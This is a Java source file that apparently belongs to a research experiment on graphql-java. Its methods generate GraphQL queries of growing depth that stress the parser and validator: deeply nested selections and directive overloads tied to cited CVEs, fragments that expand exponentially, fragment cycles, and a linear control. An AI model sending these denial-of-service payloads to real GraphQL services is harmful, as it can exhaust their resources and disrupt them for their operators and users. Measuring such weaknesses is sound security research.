package io.github.ssc_fort.experiments.graphql;

import java.nio.charset.StandardCharsets;

/**
 * Depth-parameterised GraphQL query generators {@code g(n)} for the graphql-java experiment. Each
 * returns a GraphQL document (plain text), so <b>no library is needed to generate</b> — the trigger
 * (graphql-java's {@code Parser.parse} or {@code GraphQL.execute}) is where the recursive/combinatorial
 * work runs. All queries are valid against the schema {@code type Query { a: Query  b: String }}.
 */
public final class GraphQLGenerators {

    private GraphQLGenerators() {}

    // ---- 01: deeply nested selection {a{a{...b...}}} -> parser/validation recursion (CVE-2023-28867) ----
    public static byte[] nestedQuery(int depth) {
        String inner = "b";
        for (int i = 0; i < depth; i++) inner = "a{" + inner + "}";
        return ("query{" + inner + "}").getBytes(StandardCharsets.UTF_8);
    }

    // ---- 02: nested fragments -> 2^n field expansion at validation (the strong candidate) ----
    public static byte[] nestedFragments(int depth) {
        StringBuilder sb = new StringBuilder("query{...F").append(depth).append("}");
        sb.append(" fragment F0 on Query{b}");
        for (int k = 1; k <= depth; k++)
            sb.append(" fragment F").append(k).append(" on Query{...F").append(k - 1)
              .append(" ...F").append(k - 1).append("}");
        return sb.toString().getBytes(StandardCharsets.UTF_8);
    }

    // ---- 03: directive overload {b @x @x ... @x} -> parse-time blow-up (CVE-2022-37734) ----
    public static byte[] directiveOverload(int depth) {
        StringBuilder sb = new StringBuilder("query{b");
        for (int i = 0; i < depth; i++) sb.append(" @x");
        sb.append("}");
        return sb.toString().getBytes(StandardCharsets.UTF_8);
    }

    // ---- 04: fragment cycle F1->F2->...->Fn->F1 -> validator must detect the cycle ----
    public static byte[] fragmentCycle(int depth) {
        int n = Math.max(1, depth);
        StringBuilder sb = new StringBuilder("query{...F1}");
        for (int k = 1; k <= n; k++) {
            int next = (k < n) ? (k + 1) : 1;
            sb.append(" fragment F").append(k).append(" on Query{b ...F").append(next).append("}");
        }
        return sb.toString().getBytes(StandardCharsets.UTF_8);
    }

    // ---- control: n aliased fields {a0:b a1:b ...} (linear) ----
    public static byte[] flat(int n) {
        StringBuilder sb = new StringBuilder("query{");
        for (int i = 0; i < n; i++) { if (i > 0) sb.append(" "); sb.append("a").append(i).append(":b"); }
        sb.append("}");
        return sb.toString().getBytes(StandardCharsets.UTF_8);
    }

    public static void main(String[] args) throws Exception {
        String dir = args.length > 0 ? args[0] : ".";
        int n = args.length > 1 ? Integer.parseInt(args[1]) : 6;
        java.nio.file.Files.write(java.nio.file.Paths.get(dir, "nested-query-" + n + ".graphql"), nestedQuery(n));
        java.nio.file.Files.write(java.nio.file.Paths.get(dir, "nested-fragments-" + n + ".graphql"), nestedFragments(n));
        java.nio.file.Files.write(java.nio.file.Paths.get(dir, "directive-overload-" + n + ".graphql"), directiveOverload(n));
        java.nio.file.Files.write(java.nio.file.Paths.get(dir, "fragment-cycle-" + n + ".graphql"), fragmentCycle(n));
        System.out.println("wrote 4 samples at depth " + n);
    }
}
